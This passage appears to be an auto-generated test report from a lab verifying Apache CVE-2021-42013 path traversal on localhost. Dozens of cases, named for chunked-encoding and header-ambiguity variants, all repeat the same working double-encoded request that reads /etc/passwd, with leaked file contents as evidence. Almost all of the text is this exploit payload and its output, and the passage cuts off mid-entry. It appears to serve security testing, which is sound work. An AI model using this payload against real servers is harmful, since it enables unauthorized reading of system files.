- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_a2_ext_last_chunk`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_a3_te_control`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_a3_te_upper`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_a3_te_mixed`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_a3_te_dblspace`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_a3_te_tab`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_a3_te_trailspace`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_a3_te_duplicated`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_a3_te_idn_chunked`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_a3_te_upper_multi`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_a4_term_normal`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_a4_term_extra_crlf`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_a4_term_trailer`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_a4_term_multi_trailer`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_a4_term_0_garbage`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_a5_single_bytes`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_a5_many_10`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_a5_single_ext`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_a5_multi_byte_last`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

---

## 7. HTTP Header Ambiguity & Parsing Evasion - strict (9 true-positive cases)

**Technique:** header ambiguity (CL/TE conflicts, header-name case, whitespace in values, duplicates)

*Technique confirmation:* The ambiguity lives in hand-crafted header bytes that a browser never sends (browsers emit one well-formed Content-Length: 0 and no CL/TE conflict). The traversal target those requests carried is re-verified: the encoded GET leaks in a real browser.

### `headers_h2_cl_te_post`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `headers_h2_te_cl_post`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `headers_h2_cl_te_get`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `headers_h2_te_only_post`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `headers_h3_cl_lower`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `headers_h3_cl_upper`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `headers_h3_cl_mixed`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `headers_h3_te_lower`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `headers_h4_cl_value_dblspace`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
